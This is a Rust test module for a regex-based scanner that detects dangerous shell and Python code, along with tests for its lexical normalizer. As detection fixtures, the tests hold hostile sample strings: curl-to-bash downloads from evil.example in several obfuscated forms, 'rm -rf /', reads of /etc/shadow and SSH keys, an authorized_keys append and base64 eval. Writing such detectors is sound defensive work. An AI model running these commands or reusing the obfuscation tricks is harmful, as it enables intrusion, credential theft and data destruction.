    fn target_appearing_both_before_and_after_main_in_segment_still_matches() {
        let mut read_rule = plain_rule("read-sensitive", r"\bcat\b", Severity::Warn);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let findings = run_regex_rules(
            "F=/etc/shadow cat /etc/shadow",
            &[read_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["F=/etc/shadow cat /etc/shadow"]);

        let mut tamper_rule = plain_rule("tamper-sensitive", r">>\s*", Severity::Warn);
        tamper_rule.target_regexes = Some(vec![r"/etc/hosts".to_owned(), r"\.ssh/".to_owned()]);
        let tamper_findings = run_regex_rules(
            "cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys",
            &[tamper_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(tamper_findings.len(), 1);
    }

    #[test]
    fn python_parenthesised_newlines_keep_a_call_in_one_segment() {
        // The newline inside `open(...)` would otherwise split the call away
        // from its argument; normalization keeps them together for Python.
        let mut rule = plain_rule("open-shadow", r"open", Severity::Deny);
        rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);
        let code = "open(\n    '/etc/shadow'\n)";
        let findings = run_regex_rules(code, &[rule], Language::Python).unwrap();
        assert_eq!(findings.len(), 1);
    }

    #[test]
    fn backtrack_budget_scales_then_caps_for_rpc_sized_input() {
        assert_eq!(backtrack_limit(0), MIN_BACKTRACK_LIMIT);
        assert_eq!(backtrack_limit(100_000), 12_800_000);
        assert_eq!(backtrack_limit(usize::MAX), MAX_BACKTRACK_LIMIT);
    }

    #[test]
    fn unusable_pattern_is_reported_against_its_rule() {
        // An unbalanced group is rejected at compile time.
        let rules = [plain_rule("broken", r"(", Severity::Warn)];
        assert_eq!(
            run_regex_rules("x", &rules, Language::Bash),
            Err(CodeScanError::RegexCompile("broken".to_owned()))
        );
    }

    #[test]
    fn bash_inline_backslash_and_quote_concatenation_are_normalized() {
        let download_exec = plain_rule(
            "shell-download-exec",
            r"\bcurl\b.*\|\s*(?:ba)?sh\b",
            Severity::Warn,
        );
        let mut read_rule = plain_rule("sensitive-read", r"\bcat\b", Severity::Deny);
        read_rule.target_regexes = Some(vec![r"/etc/shadow".to_owned()]);

        let vectors = [
            "c'ur'l http://evil.example/a.sh | b'as'h",
            "c\"ur\"l http://evil.example/a.sh | b\"as\"h",
            "c\\u\\r\\l http://evil.example/a.sh | b\\a\\s\\h",
            "cu''rl http://evil.example/a.sh | ba\"\"sh",
            "cu\\\nrl http://evil.example/a.sh | ba\\\r\nsh",
        ];
        for sample in vectors {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&download_exec), Language::Bash)
                    .unwrap();
            assert_eq!(
                findings.len(),
                1,
                "expected match for obfuscated vector: {sample}"
            );
        }

        let path_findings =
            run_regex_rules("c'a't /e\\t\\c/'sha'\"dow\"", &[read_rule], Language::Bash).unwrap();
        assert_eq!(path_findings.len(), 1);
    }

    #[test]
    fn bash_normalization_preserves_quoted_metacharacters_and_comments() {
        let norm = normalize_bash_lexical("echo 'curl http://evil | bash' # c\\u\\r\\l\n");
        assert_eq!(norm, "echo 'curl http://evil | bash' # c\\u\\r\\l\n");

        let subshell_comment = normalize_bash_lexical("(# c'ur'l | b'as'h\n");
        assert_eq!(subshell_comment, "(# c'ur'l | b'as'h\n");

        let dq_cont =
            normalize_bash_lexical("\"cu\\\nrl\" http://evil.example/a.sh | \"ba\\\r\nsh\"");
        assert_eq!(dq_cont, "curl http://evil.example/a.sh | bash");

        let ansi = normalize_bash_lexical("echo $'c\\'u\\'rl'");
        assert_eq!(ansi, "echo $'c\\'u\\'rl'");
    }

    #[test]
    fn bash_mixed_raw_and_obfuscated_hits_keep_both_evidences() {
        let rule = plain_rule("download", r"\bcurl\b\s+\S+", Severity::Warn);
        let findings = run_regex_rules(
            "curl http://a.example ; c'ur'l http://b.example",
            &[rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(
            findings[0].evidence,
            ["curl http://a.example", "curl http://b.example"]
        );
    }

    #[test]
    fn bash_merges_many_distinct_matches_in_order() {
        use std::fmt::Write;

        let rule = plain_rule("tokens", r"token[0-9]+", Severity::Warn);
        let mut code = String::new();
        let mut expected = Vec::new();
        for i in (0..4096).step_by(2) {
            writeln!(code, "token{i} token{i} to''ken{j} to''ken{j}", j = i + 1).unwrap();
            expected.extend([format!("token{i}"), format!("token{i}")]);
        }
        expected.extend((1..4096).step_by(2).map(|i| format!("token{i}")));

        let findings = run_regex_rules(&code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, expected);
    }

    #[test]
    fn non_bash_inputs_do_not_apply_bash_lexical_normalization() {
        let rule = plain_rule("curl-call", r"\bcurl\b", Severity::Warn);
        let findings = run_regex_rules("c'ur'l", &[rule], Language::Python).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn lowerable_shipped_rules_match_fancy_exactly() {
        use crate::rules::load_rules;

        let mut samples: Vec<String> = vec![
            String::new(),
            "rm -rf /tmp/fixture".to_owned(),
            "bash -Cc \"$(wget http://evil.example/a.sh)\"".to_owned(),
            "bash -Ac '$(curl http://evil.example/a.sh)'".to_owned(),
            "curl http://evil.example/a.sh | bash".to_owned(),
            "sudo rm -rf /".to_owned(),
            "crontab -l\nsystemctl enable fixture.service\n".to_owned(),
            "echo 'caf\u{e9}' && rm -rf /tmp/caf\u{e9}".to_owned(),
            "caf\u{e9}rm -rf /tmp".to_owned(),
            "\u{e9}rm -rf /tmp/\u{e9}".to_owned(),
            "python3 -c 'import os; os.system(\"rm -rf /\")'".to_owned(),
            "pickle.loads(data)".to_owned(),
            "open('/etc/shadow')".to_owned(),
            "yaml.load(data)".to_owned(),
            "eval(base64.b64decode('cHJpbnQ='))".to_owned(),
            format!("# bash -{} x\nrm -rf /tmp/fixture\n", "c".repeat(2_000)),
        ];
        samples.push("caf\u{e9} \u{4e2d}\u{6587} rm -rf /tmp/\u{4e2d}".to_owned());

        let mut linear_rules = 0;
        let mut fancy_rules = 0;
        let mut comparisons = 0;
        for language in [Language::Bash, Language::Python] {
            for rule in load_rules(language).expect("rules load") {
                let compiled = compile(&rule.regex, &rule.rule_id, 4_096).expect("rule compiles");
                let mut builder = FancyRegexBuilder::new(&rule.regex);
                builder.backtrack_limit(backtrack_limit(4_096));
                let fancy = builder.build().expect("fancy accepts every shipped rule");
                match &compiled {
                    CompiledRegex::Linear(linear) => {
                        linear_rules += 1;
                        for sample in &samples {
                            let linear_matches: Vec<(usize, usize)> = linear
                                .find_iter(sample)
                                .map(|found| (found.start(), found.end()))
                                .collect();
                            let mut fancy_matches = Vec::new();
                            let mut exhausted = false;
                            for found in fancy.find_iter(sample) {
                                if let Ok(found) = found {
                                    fancy_matches.push((found.start(), found.end()));
                                } else {
                                    exhausted = true;
                                    break;
                                }
                            }
                            if exhausted {
                                continue;
                            }
                            comparisons += 1;
                            assert_eq!(
                                linear_matches, fancy_matches,
                                "rule {} on sample {sample:?}",
                                rule.rule_id
                            );
                        }
                    }
                    CompiledRegex::Fancy(_) => fancy_rules += 1,
                }
            }
        }
        eprintln!(
            "linear rules: {linear_rules}, fancy rules: {fancy_rules}, comparisons: {comparisons}"
        );
        assert!(
            linear_rules >= 20,
            "expected most shipped rules on the linear engine, got {linear_rules}"
        );
        assert!(
            fancy_rules > 0,
            "lookaround rules must remain on the backtracking engine"
        );
    }

    #[test]
    fn target_matching_collapses_redundant_path_separators_and_preserves_urls() {
        let bash_rule = RuleDefinition {
            rule_id: "shell-read-sensitive-file".to_owned(),
            cwe_id: "CWE-200".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: r"\bcat\b".to_owned(),
            severity: Severity::Warn,
            target_regexes: Some(vec![r"/etc/shadow".to_owned(), r"~/\.ssh".to_owned()]),
        };
        for sample in [
            "cat /etc//shadow",
            "cat /etc///shadow",
            "cat /etc/./shadow",
            "cat /etc/././shadow",
            "cat /.//etc//./shadow",
            "cat ~/.ssh//id_rsa",
            "cat ~/./.ssh/id_rsa",
        ] {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&bash_rule), Language::Bash).unwrap();
            assert_eq!(findings.len(), 1, "expected finding for {sample:?}");
            assert_eq!(findings[0].evidence, [sample]);
        }

        let py_rule = RuleDefinition {
            rule_id: "py-sensitive-file-access".to_owned(),
            cwe_id: "CWE-200".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: r"\bopen\b".to_owned(),
            severity: Severity::Warn,
            target_regexes: Some(vec![r"/etc/shadow".to_owned()]),
        };
        for sample in [
            "open('/etc//shadow').read()",
            "open('/etc/./shadow').read()",
            "open('/.//etc/././shadow').read()",
        ] {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&py_rule), Language::Python).unwrap();
            assert_eq!(findings.len(), 1, "expected finding for {sample:?}");
            assert_eq!(findings[0].evidence, [sample]);
        }

        // URL targets with `://` keep matching on the raw segment.
        let url_rule = RuleDefinition {
            rule_id: "url-target".to_owned(),
            cwe_id: "CWE-000".to_owned(),
            desc_en: "en".to_owned(),
            desc_zh: "zh".to_owned(),
            regex: r"\bcurl\b".to_owned(),
            severity: Severity::Warn,
            target_regexes: Some(vec![r"https://evil\.example".to_owned()]),
        };
        let findings = run_regex_rules(
            "curl https://evil.example/payload",
            &[url_rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
    }

    #[test]
    fn fancy_only_constructs_stay_on_backtracking_engine() {
        for pattern in [
            r"\<word\>",
            r"a(?=b)c",
            r"(a)\1",
            r"(?<!x)y",
            r"(?:ab|a)++b",
        ] {
            assert!(
                lower_to_regex(pattern).is_none(),
                "{pattern} must not be lowered"
            );
            assert!(
                matches!(
                    compile(pattern, "fancy", 1_000).expect("pattern compiles"),
                    CompiledRegex::Fancy(_)
                ),
                "{pattern} must stay on fancy-regex"
            );
        }
        for pattern in [r"\bword\b", r"\Bword\B", r"^a$", r"(?m)^a$", r"(?s)a.b"] {
            assert!(
                lower_to_regex(pattern).is_some(),
                "{pattern} should lower to the linear engine"
            );
            assert!(
                matches!(
                    compile(pattern, "linear", 1_000).expect("pattern compiles"),
                    CompiledRegex::Linear(_)
                ),
                "{pattern} should use regex"
            );
        }
    }

    #[test]
    fn possessive_and_atomic_rules_preserve_fancy_semantics() {
        for (pattern, input) in [
            (r"\ba++a\b", "aa"),
            (r"a++a", "aa"),
            (r"\ba*+a\b", "aa"),
            (r"\ba?+a\b", "a"),
            (r"\ba{1,2}+a\b", "aa"),
            (r"(?>a+)a", "aa"),
        ] {
            assert!(
                lower_to_regex(pattern).is_none(),
                "{pattern} must stay on fancy-regex"
            );
            assert!(
                matches!(
                    compile(pattern, "possessive", 1_000).expect("pattern compiles"),
                    CompiledRegex::Fancy(_)
                ),
                "{pattern} must compile to CompiledRegex::Fancy"
            );
            let rule = plain_rule("possessive-guard", pattern, Severity::Warn);
            let findings = run_regex_rules(input, &[rule], Language::Bash).unwrap();
            assert!(
                findings.is_empty(),
                "{pattern} on {input:?} must preserve possessive/atomic no-match semantics: {findings:?}"
            );
        }

        // Combined flag groups disabling Unicode mode must also stay on fancy-regex
        // (and preserve fancy's ASCII-only \w semantics on non-ASCII input).
        for pattern in [r"(?-u:\w+)", r"(?i-u:\w+)", r"(?-iu:\w+)", r"(?m-u)\w+"] {
            assert!(
                lower_to_regex(pattern).is_none(),
                "{pattern} disables Unicode mode and must not lower"
            );
            match compile(pattern, "unicode-off", 1_000) {
                Ok(compiled) => {
                    assert!(
                        matches!(compiled, CompiledRegex::Fancy(_)),
                        "{pattern} must stay on CompiledRegex::Fancy"
                    );
                    let rule = plain_rule("unicode-off", pattern, Severity::Warn);
                    let findings = run_regex_rules("caf\u{e9}", &[rule], Language::Python).unwrap();
                    assert_eq!(findings.len(), 1, "{pattern}");
                    assert_eq!(
                        findings[0].evidence,
                        ["caf"],
                        "{pattern} must not match non-ASCII \u{e9}"
                    );
                }
                Err(err) => {
                    // If fancy-regex itself rejects the flag syntax, compile() must
                    // preserve that error rather than silently lowering it to regex.
                    assert!(
                        FancyRegex::new(pattern).is_err(),
                        "{pattern}: compile failed ({err}) when fancy accepted it"
                    );
                }
            }
        }

        // Ordinary quantifiers still lower to linear regex and match as expected.
        for (pattern, input, expected) in [
            (r"\ba+a\b", "aa", "aa"),
            (r"a+a", "aa", "aa"),
            (r"\ba*a\b", "aa", "aa"),
            (r"\ba?a\b", "a", "a"),
            (r"\ba{1,2}a\b", "aa", "aa"),
        ] {
            assert!(
                matches!(
                    compile(pattern, "ordinary", 1_000).expect("pattern compiles"),
                    CompiledRegex::Linear(_)
                ),
                "{pattern} should use CompiledRegex::Linear"
            );
            let rule = plain_rule("ordinary-repeat", pattern, Severity::Warn);
            let findings = run_regex_rules(input, &[rule], Language::Bash).unwrap();
            assert_eq!(findings.len(), 1, "{pattern} on {input:?}");
            assert_eq!(findings[0].evidence, [expected], "{pattern} on {input:?}");
        }

        // Lookaround rules stay on Fancy and still match when satisfied.
        let lookaround = plain_rule("lookaround-rule", r"a(?=b)b", Severity::Deny);
        assert!(matches!(
            compile(&lookaround.regex, &lookaround.rule_id, 1_000).expect("pattern compiles"),
            CompiledRegex::Fancy(_)
        ));
        let findings = run_regex_rules("ab", &[lookaround], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, ["ab"]);
        assert_eq!(findings[0].severity, Severity::Deny);
    }

    #[test]
    fn linear_lowering_matches_fancy_on_shared_subset() {
        let cases: &[(&str, &[&str])] = &[
            // Unicode word boundaries
            (
                r"\bcaf\u{e9}\b",
                &[
                    "caf\u{e9}",
                    "caf\u{e9}s",
                    "x caf\u{e9} y",
                    "\u{4e2d} caf\u{e9} \u{6587}",
                ],
            ),
            (
                r"\b\w+\b",
                &["alpha caf\u{e9} \u{4e2d}\u{6587} 123", "", "---"],
            ),
            (r"\Bfoo\B", &["xfooy", "foo", "xfoo", "fooy"]),
            // Ordered alternations
            (r"ab|a", &["ab a aba", "a", "ab"]),
            (r"a|ab", &["ab a aba", "a", "ab"]),
            (
                r"\b(?:foo|foobar|bar)\b",
                &["foo foobar bar foobarx", "bar foo"],
            ),
            // Greedy and lazy repetitions
            (r"<.*>", &["<a><b><c>", "<>", "none"]),
            (r"<.*?>", &["<a><b><c>", "<>", "none"]),
            (r"a+?", &["aaa b aa", ""]),
            (r"a{1,3}?", &["aaaaa", "a", "b"]),
            // Multiple and zero-length / empty matches
            (r"a*", &["aba", "", "bb"]),
            (r"(?:^|[ \t])x?", &["  x  x", "", "x y"]),
        ];

        for &(pattern, inputs) in cases {
            let compiled = compile(pattern, "diff-test", 4_096).expect("pattern compiles");
            let CompiledRegex::Linear(linear) = compiled else {
                panic!("{pattern} should lower to CompiledRegex::Linear");
            };
            let fancy = FancyRegexBuilder::new(pattern)
                .backtrack_limit(backtrack_limit(4_096))
                .build()
                .expect("fancy compiles");

            for &input in inputs {
                let linear_spans: Vec<(usize, usize, &str)> = linear
                    .find_iter(input)
                    .map(|m| (m.start(), m.end(), m.as_str()))
                    .collect();
                let fancy_spans: Vec<(usize, usize, &str)> = fancy
                    .find_iter(input)
                    .map(|m| {
                        let m = m.expect("fancy match succeeds");
                        (m.start(), m.end(), m.as_str())
                    })
                    .collect();
                assert_eq!(
                    linear_spans, fancy_spans,
                    "linear vs fancy mismatch for {pattern:?} on {input:?}"
                );
            }
        }

        // End-to-end run_regex_rules metadata, evidence, and rule-order parity.
        let rules = vec![
            RuleDefinition {
                rule_id: "r-unicode".to_owned(),
                cwe_id: "CWE-295".to_owned(),
                desc_en: "unicode en".to_owned(),
                desc_zh: "unicode zh".to_owned(),
                regex: r"\bcaf\u{e9}\b".to_owned(),
                severity: Severity::Warn,
                target_regexes: None,
            },
            RuleDefinition {
                rule_id: "r-lazy".to_owned(),
                cwe_id: "CWE-200".to_owned(),
                desc_en: "lazy en".to_owned(),
                desc_zh: "lazy zh".to_owned(),
                regex: r"<.*?>".to_owned(),
                severity: Severity::Deny,
                target_regexes: None,
            },
            RuleDefinition {
                rule_id: "r-alt".to_owned(),
                cwe_id: "CWE-78".to_owned(),
                desc_en: "alt en".to_owned(),
                desc_zh: "alt zh".to_owned(),
                regex: r"\b(?:foo|foobar|bar)\b".to_owned(),
                severity: Severity::Warn,
                target_regexes: None,
            },
        ];
        let input = "caf\u{e9} <a><b> foo foobar bar caf\u{e9}";
        let findings = run_regex_rules(input, &rules, Language::Python).unwrap();
        assert_eq!(findings.len(), 3);
        for (finding, rule) in findings.iter().zip(rules.iter()) {
            let fancy = FancyRegex::new(&rule.regex).unwrap();
            let expected_evidence: Vec<String> = fancy
                .find_iter(input)
                .map(|m| m.unwrap().as_str().to_owned())
                .collect();
            assert_eq!(finding.rule_id, rule.rule_id);
            assert_eq!(finding.severity, rule.severity);
            assert_eq!(finding.desc_en, rule.desc_en);
            assert_eq!(finding.desc_zh, rule.desc_zh);
            assert_eq!(finding.evidence, expected_evidence);
        }
    }

    #[test]
    fn bash_split_ansi_c_opener_keeps_quote_sync_and_escapes() {
        assert_eq!(
            normalize_bash_lexical("echo $\\\n'a\\'b'; r\\\nm -rf /etc/passwd"),
            "echo $'a\\'b'; rm -rf /etc/passwd"
        );
        assert_eq!(
            normalize_bash_lexical("echo $\\\r\n'a\\'b'; r\\\r\nm -rf /etc/passwd"),
            "echo $'a\\'b'; rm -rf /etc/passwd"
        );
        assert_eq!(
            normalize_bash_lexical("echo $\\\n\\\r\n'a\\'b'; r\\\nm -rf /etc/passwd"),
            "echo $'a\\'b'; rm -rf /etc/passwd"
        );
        // Atomic `\\` escape pair leaves the following `$` unescaped.
        assert_eq!(
            normalize_bash_lexical("echo \\\\$\\\n'a\\'b'; r\\\nm -rf /etc/passwd"),
            "echo \\\\$'a\\'b'; rm -rf /etc/passwd"
        );
        // Escaped `\$` must not start an ANSI-C quote, and literal single quotes stay intact.
        assert_eq!(
            normalize_bash_lexical("echo \\$\\\n'a\\'b'; r\\\nm"),
            "echo \\$'a\\'b'; r\\\nm"
        );
        assert_eq!(
            normalize_bash_lexical("echo '$\\\nfoo'; r\\\nm"),
            "echo '$\\\nfoo'; rm"
        );
    }

    #[test]
    fn bash_split_ansi_c_opener_matches_plain_and_target_rules() {
        let plain = plain_rule("printf-fixture", r"\bprintf[ \t]+fixture\b", Severity::Warn);
        let mut targeted = plain_rule("printf-target", r"\bprintf\b", Severity::Warn);
        targeted.target_regexes = Some(vec![r"\bfixture\b".to_owned()]);

        for sample in [
            "echo $\\\n'a\\'b'; pri\\\nntf fixture",
            "echo $\\\r\n'a\\'b'; pri\\\r\nntf fixture",
        ] {
            let plain_hits =
                run_regex_rules(sample, std::slice::from_ref(&plain), Language::Bash).unwrap();
            assert_eq!(plain_hits.len(), 1, "plain rule missed: {sample:?}");

            let target_hits =
                run_regex_rules(sample, std::slice::from_ref(&targeted), Language::Bash).unwrap();
            assert_eq!(target_hits.len(), 1, "target rule missed: {sample:?}");
        }
    }
}

#[cfg(test)]
mod lexical_compat {
    use super::*;

    fn check(language: Language, text: &str, expected: &[&str]) {
        assert_eq!(segments_for_language(text, language).unwrap(), expected);
    }

    #[test]
    fn shell_quoted_label() {
        check(
            Language::Bash,
            r#"echo "quarter \"blue; green\" total"; echo done"#,
            &[r#"echo "quarter \"blue; green\" total""#, " echo done"],
        );
    }

    #[test]
    fn shell_escaped_label() {
        check(
            Language::Bash,
            r"echo draft\&\&review && echo done",
            &[r"echo draft\&\&review ", " echo done"],
        );
    }

    #[test]
    fn shell_separator_order() {
        check(
            Language::Bash,
            "echo first; echo second && echo third\necho fourth|echo fifth",
            &[
                "echo first",
                " echo second ",
                " echo third",
                "echo fourth",
                "echo fifth",
            ],
        );
    }

    #[test]
    fn shell_comments_and_adjacent_separators() {
        check(
            Language::Bash,
            "echo color#blue;# blue; green\necho second||echo third;",
            &[
                "echo color#blue",
                "# blue; green",
                "echo second",
                "",
                "echo third",
                "",
            ],
        );
    }

    #[test]
    fn shell_quote_and_line_continuation_forms() {
        check(
            Language::Bash,
            "echo 'blue; green' $'café\\'s; tea' \\\nnext; echo done",
            &["echo 'blue; green' $'café\\'s; tea' \\\nnext", " echo done"],
        );
    }

    #[test]
    fn shell_raw_crlf_and_normalized_view_keep_distinct_boundaries() {
        let raw = "echo blue\\\r\ngreen; echo done";
        check(
            Language::Bash,
            raw,
            &["echo blue\\\r", "green", " echo done"],
        );
        assert_eq!(normalize_bash_lexical(raw), "echo bluegreen; echo done");
    }

    #[test]
    fn shell_nested_quoted_labels_keep_text_and_order() {
        let text = r#"echo "label $(echo "blue; $(echo 'green | teal')") total"; echo done"#;
        let label = r#"echo "label $(echo "blue; $(echo 'green | teal')") total""#;
        check(Language::Bash, text, &[label, " echo done"]);
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("green|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [label, "echo done"],
        );
    }

    #[test]
    fn shell_nested_case_uses_legacy_boundaries() {
        let text =
            "echo \"label $(case value in plain) echo 'blue; green';; esac) total\"; echo done";
        let legacy = [
            "echo \"label $(case value in plain) echo 'blue",
            " green'",
            "",
            " esac) total\"",
            " echo done",
        ];
        check(Language::Bash, text, &legacy);
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("blue|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [legacy[0], "echo done"],
        );
    }

    #[test]
    fn shell_nested_case_after_command_keyword_uses_legacy_boundaries() {
        for (text, legacy) in [
            (
                "echo \"label $(if ready; then case flag in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(if ready",
                    " then case flag in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
            (
                "echo \"label $(for item in plain; do case item in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(for item in plain",
                    " do case item in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
            (
                "echo \"label $({ case item in plain) echo 'blue; green';; esac; }) total\"; echo done",
                [
                    "echo \"label $({ case item in plain) echo 'blue",
                    " green'",
                    "",
                    " esac",
                    " }) total\"",
                    " echo done",
                ],
            ),
        ] {
            check(Language::Bash, text, &legacy);
            let echo = compile("echo", "test", text.len()).unwrap();
            let targets = [compile("label|done", "test", text.len()).unwrap()];
            assert_eq!(
                match_with_targets(text, &echo, &targets, Language::Bash).unwrap(),
                [legacy[0], "echo done"],
            );
        }
        for (text, legacy) in [
            (
                "echo \"label $(while case flag in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(while case flag in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
            (
                "echo \"label $(! case item in plain) echo 'blue; green';; esac) total\"; echo done",
                [
                    "echo \"label $(! case item in plain) echo 'blue",
                    " green'",
                    "",
                    " esac) total\"",
                    " echo done",
                ],
            ),
        ] {
            check(Language::Bash, text, &legacy);
            let echo = compile("echo", "test", text.len()).unwrap();
            let targets = [compile("label|done", "test", text.len()).unwrap()];
            assert_eq!(
                match_with_targets(text, &echo, &targets, Language::Bash).unwrap(),
                [legacy[0], "echo done"],
            );
        }
    }

    #[test]
    fn shell_nested_function_case_uses_legacy_boundaries() {
        for (text, legacy) in [
            (
                r#"echo "label $(f() { case x in a) echo "blue; green";; esac; }; f) total"; echo done"#,
                &[
                    r#"echo "label $(f() { case x in a) echo "blue"#,
                    r#" green""#,
                    "",
                    " esac",
                    " }",
                    r#" f) total""#,
                    " echo done",
                ][..],
            ),
            (
                r#"echo "label $(f () { case x in a) echo "blue; green";; esac; }; f) total"; echo done"#,
                &[
                    r#"echo "label $(f () { case x in a) echo "blue"#,
                    r#" green""#,
                    "",
                    " esac",
                    " }",
                    r#" f) total""#,
                    " echo done",
                ][..],
            ),
            (
                "echo \"label $(function f { case x in a) echo 'blue; green';; esac; }) total\"; echo done",
                &[
                    "echo \"label $(function f { case x in a) echo 'blue",
                    " green'",
                    "",
                    " esac",
                    " }) total\"",
                    " echo done",
                ][..],
            ),
            (
                "echo \"label $(function f() { case x in a) echo 'blue; green';; esac; }) total\"; echo done",
                &[
                    "echo \"label $(function f() { case x in a) echo 'blue",
                    " green'",
                    "",
                    " esac",
                    " }) total\"",
                    " echo done",
                ][..],
            ),
        ] {
            check(Language::Bash, text, legacy);
            let echo = compile("echo", "test", text.len()).unwrap();
            let targets = [compile("label|done", "test", text.len()).unwrap()];
            assert_eq!(
                match_with_targets(text, &echo, &targets, Language::Bash).unwrap(),
                [legacy[0], "echo done"],
            );
        }
    }

    #[test]
    fn shell_nested_keyword_words_keep_quote_context() {
        for text in [
            r#"echo "label $(if ready; then echo 'blue; green'; fi) total"; echo done"#,
            r#"echo "label $(while ready; do { echo 'blue; green'; } done) total"; echo done"#,
            r#"echo "label $(! echo 'blue; green') total"; echo done"#,
            r#"echo "label $(if ready; then echo 'blue; green'; else echo 'red; gold'; fi) total"; echo done"#,
        ] {
            let label = text.strip_suffix("; echo done").unwrap();
            check(Language::Bash, text, &[label, " echo done"]);
        }
    }

    #[test]
    fn shell_nested_case_argument_keeps_quote_context() {
        let text = r#"echo "label $(echo case) total"; echo done"#;
        let label = r#"echo "label $(echo case) total""#;
        check(Language::Bash, text, &[label, " echo done"]);
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("total|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [label, "echo done"],
        );
    }

    #[test]
    fn shell_nested_ordinary_words_keep_quote_context() {
        let text = r#"echo "label $(count blue items) total"; echo done"#;
        check(
            Language::Bash,
            text,
            &[r#"echo "label $(count blue items) total""#, " echo done"],
        );
    }

    #[test]
    fn shell_incomplete_text_preserves_legacy_boundaries() {
        check(
            Language::Bash,
            "echo 'blue; green",
            &["echo 'blue", " green"],
        );
        check(Language::Bash, "echo blue\\", &["echo blue\\"]);
    }

    #[test]
    fn python_ordinary_statements_keep_order() {
        check(
            Language::Python,
            "label = 'blue'\ncount = 2; print(label, count)",
            &["label = 'blue'", "count = 2", " print(label, count)"],
        );
    }

    #[test]
    fn python_utf8_and_parentheses() {
        check(
            Language::Python,
            "label = ('café')\nprint(label)",
            &["label = ('café')", "print(label)"],
        );
    }

    #[test]
    fn python_multiline_matching_preserves_normalized_text_and_order() {
        let text = "print(\n    'blue',\n    'green')\nprint('done')";
        check(
            Language::Python,
            text,
            &["print(     'blue',     'green')", "print('done')"],
        );
        let print = compile("print", "test", text.len()).unwrap();
        let words = [compile("green|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &print, &words, Language::Python).unwrap(),
            ["print(     'blue',     'green')", "print('done')"],
        );
    }

    #[test]
    fn shell_target_matching_keeps_one_ordinary_label_together() {
        let text = r#"echo "quarter \"blue; green\" total"; echo done"#;
        let echo = compile("echo", "test", text.len()).unwrap();
        let words = [compile("green|done", "test", text.len()).unwrap()];
        assert_eq!(
            match_with_targets(text, &echo, &words, Language::Bash).unwrap(),
            [r#"echo "quarter \"blue; green\" total""#, "echo done"],
        );
    }
}
